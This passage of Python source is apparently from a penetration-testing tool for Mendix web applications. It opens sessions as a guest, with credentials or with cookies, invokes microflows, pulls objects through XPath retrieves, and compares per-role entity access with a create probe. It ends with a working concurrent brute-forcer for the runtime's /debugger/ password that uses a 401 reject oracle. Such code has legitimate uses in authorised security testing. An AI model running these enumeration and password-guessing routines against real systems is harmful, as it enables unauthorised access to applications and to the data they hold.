                              json={"action": "get_session_data", "params": {"preferredLanguages": ["en_US"]}},
                              headers={"Content-Type": "application/json", "X-Csrf-Token": csrf})
            boot = gb.json()
            return dict(c.cookies), csrf, boot
        except Exception:
            return None
        finally:
            await c.aclose()

    async def header_session(self):
        """Return (cookies, csrf, boot) for a session pre-authenticated via cookie /
        auth header (no login). None if the supplied session isn't accepted."""
        c = self._client()
        try:
            gb = await c.post(self.base + "/xas/",
                              json={"action": "get_session_data", "params": {"preferredLanguages": ["en_US"]}},
                              headers={"Content-Type": "application/json"})
            if gb.status_code == 401:
                return None
            boot = gb.json()
            return dict(c.cookies), boot.get("csrftoken", ""), boot
        except Exception:
            return None
        finally:
            await c.aclose()

    async def guest_session(self):
        """Return (cookies, csrf, boot) for a fresh anonymous session."""
        c = self._client()
        try:
            gb = await self._xas(c, {"action": "get_session_data", "params": {"preferredLanguages": ["en_US"]}})
            boot = gb.json() if gb else {}
            return dict(c.cookies), boot.get("csrftoken", ""), boot
        finally:
            await c.aclose()


# --------------------------------------------------------------------------- #
#  Stateless live primitives used by the API (microflow exec + retrieve)
# --------------------------------------------------------------------------- #
def _live_engine(base, user, pw, proxy, cookie, headers, throttle: Throttle):
    eng = MendixRecon(base, user, pw, {"proxy": proxy, "cookie": cookie, "headers": headers})
    eng.throttle = throttle
    return eng


async def _live_session(eng):
    """Best available session for a live action: auth (creds/cookie) else guest."""
    return await eng._auth_session() or await eng.guest_session()


async def execute_microflow(base, action_hash, applyto="none", guids=None, user=None, pw=None,
                            proxy=None, cookie=None, headers=None, delay=0):
    """Invoke a microflow, transparently re-logging-in once if the session lapsed."""
    base = base.rstrip("/")
    throttle = Throttle(delay)
    eng = _live_engine(base, user, pw, proxy, cookie, headers, throttle)
    params = {"actionname": action_hash, "applyto": applyto}
    if guids:
        params["guids"] = guids
    for attempt in (0, 1):
        cookies, csrf, _ = await _live_session(eng)
        async with make_client(proxy, _auth_headers(cookie, headers), throttle, timeout=20) as c:
            r = await c.post(base + "/xas/",
                             json={"action": "executeaction", "params": params},
                             headers={"Content-Type": "application/json", "X-Csrf-Token": csrf},
                             cookies=cookies)
            try:
                body = r.json()
            except Exception:
                body = r.text
            if attempt == 0 and _is_session_error(r.status_code, body):
                continue  # session expired — re-establish and retry once
            return {"status": r.status_code, "body": body, "retried": attempt == 1}


async def retrieve_xpath(base, xpath, amount=20, attrs=None, user=None, pw=None,
                         proxy=None, cookie=None, headers=None, delay=0):
    base = base.rstrip("/")
    throttle = Throttle(delay)
    eng = _live_engine(base, user, pw, proxy, cookie, headers, throttle)
    # NB: do NOT send schema "id": "" — modern Mendix (10.x) treats an empty schema-id
    # as a lookup for a registered retrieve schema, fails, and returns a masked
    # {"type":"exception","result":560}. Omitting id lets the runtime build an ad-hoc schema.
    schema = {"offset": 0, "amount": amount, "sort": [], "attributes": attrs or {}}
    for attempt in (0, 1):
        cookies, csrf, _ = await _live_session(eng)
        async with make_client(proxy, _auth_headers(cookie, headers), throttle, timeout=20) as c:
            r = await c.post(base + "/xas/",
                             json={"action": "retrieve_by_xpath", "params": {"xpath": xpath, "schema": schema}},
                             headers={"Content-Type": "application/json", "X-Csrf-Token": csrf},
                             cookies=cookies)
            try:
                body = r.json()
            except Exception:
                body = r.text
            if attempt == 0 and _is_session_error(r.status_code, body):
                continue
            return {"status": r.status_code, "body": body, "retried": attempt == 1}


async def retrieve_candidates(base, entity, amount=25, user=None, pw=None,
                              proxy=None, cookie=None, headers=None, delay=0):
    """List objects of `entity` as {guid, label, attributes} to suggest microflow guids.

    Requests the entity's readable attribute schema (from the session bootstrap) so
    each guid carries a human label (Name/Title/…); falls back to bare guids when the
    schema is unknown. Re-logs-in once on an expired session.
    """
    base = base.rstrip("/")
    throttle = Throttle(delay)
    eng = _live_engine(base, user, pw, proxy, cookie, headers, throttle)
    amount = max(1, min(int(amount or 25), 200))
    for attempt in (0, 1):
        cookies, csrf, boot = await _live_session(eng)
        schema_attrs = MendixRecon._attrs_schema(boot or {}, entity)
        schema = {"offset": 0, "amount": amount, "sort": [], "attributes": schema_attrs}
        async with make_client(proxy, _auth_headers(cookie, headers), throttle, timeout=20) as c:
            r = await c.post(base + "/xas/",
                             json={"action": "retrieve_by_xpath", "params": {"xpath": f"//{entity}", "schema": schema}},
                             headers={"Content-Type": "application/json", "X-Csrf-Token": csrf},
                             cookies=cookies)
            try:
                body = r.json()
            except Exception:
                body = None
            if attempt == 0 and _is_session_error(r.status_code, body):
                continue
            objs = []
            for o in (body.get("objects") if isinstance(body, dict) else None) or []:
                a = {k: v.get("value") for k, v in (o.get("attributes") or {}).items()}
                objs.append({"guid": o.get("guid"), "label": _pick_label(a), "attributes": a})
            return {"status": r.status_code, "entity": entity, "count": len(objs),
                    "labeled": bool(schema_attrs and objs and objs[0]["label"]),
                    "objects": objs, "body": None if objs else body}


async def verify_session(base, user=None, pw=None, proxy=None, cookie=None, headers=None, delay=0):
    """Establish a fresh live session (credentials / cookie-header / guest) and report it.

    Backs the "Re-authenticate" control: after a long throttle/cooldown a Mendix
    session lapses server-side, and reopening a saved scan drops the password from
    the live context. This re-logs-in (or re-validates the supplied cookie/header)
    and returns the identity + role list so the operator sees the refresh worked.
    """
    base = base.rstrip("/")
    throttle = Throttle(delay)
    eng = _live_engine(base, user, pw, proxy, cookie, headers, throttle)
    if user:
        kind = "credentials"
        sess = await eng.establish_session(user, pw)
    elif cookie or headers:
        kind = "cookie/header"
        sess = await eng.header_session()
    else:
        kind = "guest"
        sess = await eng.guest_session()
    if not sess:
        return {"ok": False, "kind": kind, "roles": None,
                "msg": "session not established — check credentials / that the cookie is still valid"}
    _cookies, csrf, boot = sess
    roles = (boot or {}).get("roles") or []
    return {"ok": True, "kind": kind, "roles": roles, "csrf": bool(csrf),
            "msg": f"{kind} session established" + (f" (roles: {', '.join(roles)})" if roles else "")}


async def _matrix_read(client, base, entity, cookies, csrf, req_headers, boot, deep, probe_create):
    """One entity's access for one identity: read count, optional attr set + create probe."""
    hdrs = {"Content-Type": "application/json", "X-Csrf-Token": csrf, **req_headers}
    out = {}
    try:
        r = await client.post(base + "/xas/",
                              json={"action": "retrieve_by_xpath",
                                    "params": {"xpath": f"//{entity}", "schema": {}, "count": True}},
                              headers=hdrs, cookies=cookies)
        j = r.json()
        cnt = j.get("count", "ERR") if isinstance(j, dict) else "ERR"
    except Exception:
        cnt = "ERR"
    if cnt == "ERR":
        out.update(access="denied", count=None)
    elif cnt == 0:
        out.update(access="empty", count=0)
    else:
        out.update(access="read", count=cnt)
    # deep: which attributes are readable (per-attribute access audit)
    if deep and out["access"] in ("read", "empty"):
        schema_attrs = MendixRecon._attrs_schema(boot or {}, entity)
        if schema_attrs:
            try:
                r = await client.post(base + "/xas/",
                                      json={"action": "retrieve_by_xpath",
                                            "params": {"xpath": f"//{entity}",
                                                       "schema": {"offset": 0, "amount": 1, "sort": [], "attributes": schema_attrs}}},
                                      headers=hdrs, cookies=cookies)
                j = r.json()
                objs = j.get("objects") if isinstance(j, dict) else None
                if objs:
                    out["attrs"] = sorted((objs[0].get("attributes") or {}).keys())
                else:
                    out["attrs"] = sorted(schema_attrs.keys())
            except Exception:
                pass
    # create probe: non-committing instantiate — does this role have create access?
    if probe_create:
        try:
            r = await client.post(base + "/xas/",
                                  json={"action": "create", "params": {"objecttype": entity}},
                                  headers=hdrs, cookies=cookies)
            try:
                b = r.json()
            except Exception:
                b = r.text
            denied = r.status_code in (401, 403) or (isinstance(b, dict) and b.get("type") == "exception")
            out["create"] = "denied" if denied else ("allowed" if r.status_code < 400 else "denied")
        except Exception:
            out["create"] = "err"
    return out


async def access_matrix_stream(base, entities, identities, proxy=None, delay=0,
                               deep=False, probe_create=False):
    """Compare entity access across multiple identities (users, cookie/header, and/or guest).

    identities: list of {"label","username","password","cookie","headers"};
      no username/cookie/headers => guest/anonymous.
    deep=True also records the readable attribute set per identity (per-attribute audit).
    probe_create=True adds a NON-COMMITTING create-access probe per identity.
    Yields: start -> log*(session setup) -> row*(one per entity) -> done{rows}
    """
    base = base.rstrip("/")
    throttle = Throttle(delay)
    labels = [i["label"] for i in identities]
    yield {"type": "start", "entities": entities, "identities": labels,
           "deep": deep, "probe_create": probe_create}
    async with make_client(proxy, {"User-Agent": UA}, throttle, timeout=15) as client:
        sessions: dict[str, dict | None] = {}
        for ident in identities:
            label = ident["label"]
            user, pw = ident.get("username"), ident.get("password") or ""
            cookie, ihdrs = ident.get("cookie"), ident.get("headers")
            eng = _live_engine(base, user, pw, proxy, cookie, ihdrs, throttle)
            req_headers = {k: v for k, v in _auth_headers(cookie, ihdrs).items() if k != "User-Agent"}
            if user:
                sess = await eng.establish_session(user, pw)
                if not sess:
                    yield {"type": "log", "level": "warn", "msg": f"{label}: login failed for '{user}'"}
                    sessions[label] = None
                    continue
                cookies, csrf, boot = sess
                yield {"type": "log", "level": "ok", "msg": f"{label}: authenticated as '{user}' (roles={boot.get('roles')})"}
            elif cookie or ihdrs:
                sess = await eng.header_session()
                if not sess:
                    yield {"type": "log", "level": "warn", "msg": f"{label}: supplied cookie/header not accepted (401)"}
                    sessions[label] = None
                    continue
                cookies, csrf, boot = sess
                yield {"type": "log", "level": "ok", "msg": f"{label}: cookie/header session (roles={boot.get('roles')})"}
            else:
                cookies, csrf, boot = await eng.guest_session()
                yield {"type": "log", "level": "ok", "msg": f"{label}: anonymous/guest session established"}
            sessions[label] = {"cookies": cookies, "csrf": csrf, "headers": req_headers, "boot": boot}

        rows = []
        for entity in entities:
            row = {"entity": entity, "results": {}}
            for label in labels:
                sess = sessions.get(label)
                if not sess:
                    row["results"][label] = {"access": "no-session", "count": None}
                    continue
                row["results"][label] = await _matrix_read(
                    client, base, entity, sess["cookies"], sess["csrf"], sess["headers"],
                    sess["boot"], deep, probe_create)
            rows.append(row)
            yield {"type": "row", "row": row}
        yield {"type": "done", "rows": rows}


async def bruteforce_debugger_stream(base, words, concurrency=8, proxy=None):
    """Async-generator brute force of the /debugger/ password. Yields event dicts.

    Wire format: POST /debugger/ with header  X-Debugger-Authentication: base64(password).
    Reject-oracle: a *wrong* password (and an unauthenticated request) returns 401; an
    *accepted* password gets past auth -> 200 (ok) or 400 (authed, bad debug command).
    We confirm the oracle (unauth -> 401) before sending any guess so we don't report
    false positives against a WAF / redirect / login page that answers 200 to everything.
    """
    base = base.rstrip("/")
    seen, wl = set(), []
    for w in words:
        w = (w or "").rstrip("\r\n")
        if w not in seen:
            seen.add(w)
            wl.append(w)
    total = len(wl)
    conc = max(1, min(int(concurrency or 8), 16))
    yield {"type": "start", "total": total, "concurrency": conc}

    async with httpx.AsyncClient(verify=False, timeout=12, follow_redirects=False,
                                 headers={"User-Agent": UA}, proxy=proxy) as c:
        async def hit_code(pw=None):
            headers = {"Content-Type": "application/json"}
            if pw is not None:
                headers["X-Debugger-Authentication"] = base64.b64encode(pw.encode()).decode()
            try:
                r = await c.post(base + "/debugger/", json={}, headers=headers)
                return r.status_code
            except Exception:
                return 0

        pre = await hit_code(None)
        if pre == 404:
            yield {"type": "done", "mounted": False, "found": None, "attempts": 0,
                   "msg": "/debugger/ not mounted (404) — nothing to brute force"}
            return
        if pre != 401:
            yield {"type": "done", "mounted": True, "found": None, "attempts": 0, "reliable": False,
                   "msg": f"unauth POST /debugger/ -> {pre} (expected 401). Reject-oracle "
                          "unreliable (WAF/redirect/login?), aborting to avoid false positives"}
            return
        yield {"type": "info", "msg": "/debugger/ mounted; unauth -> 401 (oracle OK). brute starting…"}

        found = None
        tried = anomalies = 0
        rl_warned = False
        i = 0
        while i < total and found is None:
            batch = wl[i:i + conc]
            codes = await asyncio.gather(*[hit_code(w) for w in batch])
            for w, sc in zip(batch, codes):
                tried += 1
                if found is None and sc in (200, 400):
                    found = w
                    yield {"type": "hit", "password": w, "attempt": tried, "code": sc}
                elif sc == 401:
                    pass
                else:
                    anomalies += 1
                    if anomalies <= 5:
                        yield {"type": "anomaly", "word": w, "code": sc}
                    if sc in (429, 503, 502) and not rl_warned:
                        rl_warned = True
                        yield {"type": "warn", "msg": f"got HTTP {sc} — likely rate-limited/WAF; "
                                                      "lower concurrency or slow down"}
            i += len(batch)
            yield {"type": "progress", "tried": tried, "total": total, "found": found}
        yield {"type": "done", "mounted": True, "found": found, "attempts": tried, "anomalies": anomalies}
